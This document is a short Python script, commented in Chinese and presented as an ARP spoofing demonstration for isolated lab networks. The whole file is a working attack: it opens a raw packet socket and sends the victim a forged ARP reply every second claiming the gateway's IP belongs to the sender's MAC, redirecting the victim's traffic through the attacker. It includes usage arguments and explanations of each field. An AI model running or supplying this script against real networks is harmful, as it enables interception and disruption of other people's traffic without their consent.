# ARP 欺骗演示：不停地告诉受害者「网关的 IP 在我这块网卡上」。只在你自己搭的隔离实验网络里运行！
# 用法：python3 arp_spoof.py <网卡> <网关IP> <受害者IP> <受害者MAC> [秒数]
import socket, struct, sys, time

iface, gw_ip, victim_ip, victim_mac = sys.argv[1:5]
seconds = int(sys.argv[5]) if len(sys.argv) > 5 else 60
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)     # 直接收发以太网帧，绕过 IP 协议栈
s.bind((iface, 0))
my_mac = s.getsockname()[4]
vm = bytes.fromhex(victim_mac.replace(":", ""))
arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)          # 以太网 / IPv4 / 长度 6 和 4 / 操作码 2 = 应答
arp += my_mac + socket.inet_aton(gw_ip)                  # 「网关 IP 的 MAC 是我」——这一句就是谎言
arp += vm + socket.inet_aton(victim_ip)
frame = vm + my_mac + b"\x08\x06" + arp                  # 以太网头：发给受害者，类型 0x0806 = ARP
print(f"每秒向 {victim_ip} 宣称 {gw_ip} 在 {my_mac.hex(':')}，持续 {seconds} 秒")
for _ in range(seconds):                                 # 要不停地发：受害者的 ARP 缓存会过期，真网关也会回应
    s.send(frame); time.sleep(1)
